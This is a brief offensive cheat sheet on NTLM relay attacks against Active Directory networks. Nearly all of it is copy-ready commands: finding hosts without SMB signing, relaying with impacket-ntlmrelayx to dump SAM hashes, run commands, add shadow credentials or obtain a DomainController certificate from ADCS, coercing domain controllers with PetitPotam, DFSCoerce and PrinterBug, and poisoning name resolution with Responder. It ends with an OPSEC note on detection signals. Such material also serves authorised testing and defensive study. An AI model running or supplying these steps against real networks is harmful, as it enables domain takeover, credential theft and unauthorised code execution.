# NTLM Relay Attacks

NTLM relay captures authentication attempts and forwards them to a target
service. You coerce a machine to authenticate to your listener, then relay
that authentication to another host where SMB signing is not enforced.

Check SMB signing across the network:

```bash
# Identify hosts without SMB signing required
crackmapexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# Alternative with nmap
nmap --script smb2-security-mode -p 445 10.10.10.0/24
```

Set up ntlmrelayx to relay captured authentication:

```bash
# Relay to targets without SMB signing, dump SAM
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

# Relay and execute a command
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami > C:\\relay_proof.txt"

# Relay to LDAP for delegation abuse or shadow credentials
impacket-ntlmrelayx -t ldaps://dc01.corp.local --shadow-credentials --shadow-target ws01$

# Relay to ADCS web enrollment for certificate theft
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

Coerce authentication with PetitPotam (MS-EFSR abuse):

```bash
# Unauthenticated coercion (patched but often still works)
python3 PetitPotam.py <LISTENER_IP> <TARGET_DC_IP>

# Authenticated coercion
python3 PetitPotam.py -u user -p password -d corp.local <LISTENER_IP> <TARGET_DC_IP>
```

Coerce with DFSCoerce (MS-DFSNM):

```bash
python3 dfscoerce.py -u user -p password -d corp.local <LISTENER_IP> <TARGET_DC_IP>
```

Coerce with PrinterBug (MS-RPRN):

```bash
python3 printerbug.py corp.local/user:password@<TARGET_DC_IP> <LISTENER_IP>
```

Set up Responder for poisoning and capture:

```bash
# Poison LLMNR/NBT-NS and capture hashes
responder -I eth0 -wFb

# Run in analysis mode first to identify traffic
responder -I eth0 -A
```

OPSEC note: NTLM relay is noisy. Responder poisoning is detectable by
monitoring for duplicate name resolution responses. PetitPotam coercion
generates event 4624 type 3 logons from the DC to your listener.

---
